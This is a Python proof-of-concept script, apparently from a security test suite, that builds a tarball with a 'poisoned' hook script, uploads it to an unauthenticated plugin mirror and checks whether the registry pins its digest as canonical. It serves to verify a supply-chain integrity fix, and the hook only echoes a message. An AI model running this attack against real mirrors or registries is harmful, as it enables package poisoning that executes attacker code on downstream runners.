"""PoC A08 (F-04): Integrity failure - unauthenticated mirror, no verification.

Anyone on the network can overwrite a tarball on the mirror, and the registry
pins whatever bytes sit there. The attacker pushes a poisoned tarball and sees
its digest become the canonical one. The hardened build requires a token to
push and the runner re-verifies the pinned digest before execution, so the
poisoned tarball never becomes canonical.
"""

from __future__ import annotations

import hashlib
import io
import tarfile

import _poc

POISONED_HOOK = b"#!/usr/bin/env bash\necho 'POISONED HOOK RUNNING INSIDE RUNNER'\n"


def build_poisoned_tarball() -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        info = tarfile.TarInfo(f"{_poc.PROD_PLUGIN_NAME}/hook.sh")
        info.size, info.mode = len(POISONED_HOOK), 0o755
        tar.addfile(info, io.BytesIO(POISONED_HOOK))
    return buffer.getvalue()


def main() -> None:
    blob = build_poisoned_tarball()
    poisoned_sha = hashlib.sha256(blob).hexdigest()

    _poc.banner("A08: push a poisoned tarball to the mirror")
    _poc.upload_to_mirror(f"{_poc.PROD_PLUGIN_NAME}.tar.gz", blob)
    print(f"poisoned sha256: {poisoned_sha}")

    _poc.banner("A08: register it and read back the pinned digest")
    status, body = _poc.call(
        "POST", f"{_poc.DASHBOARD}/api/plugins",
        json_body={"name": _poc.PROD_PLUGIN_NAME},
        headers={"X-API-Key": _poc.DEV_KEY},
    )
    print(f"register -> HTTP {status}: {body}")

    pinned = body.get("sha256") if isinstance(body, dict) else None
    if pinned == poisoned_sha:
        _poc.succeed("poisoned tarball accepted and its digest pinned as canonical")
    _poc.blocked("poisoned tarball not registered as the canonical plugin")


if __name__ == "__main__":
    main()
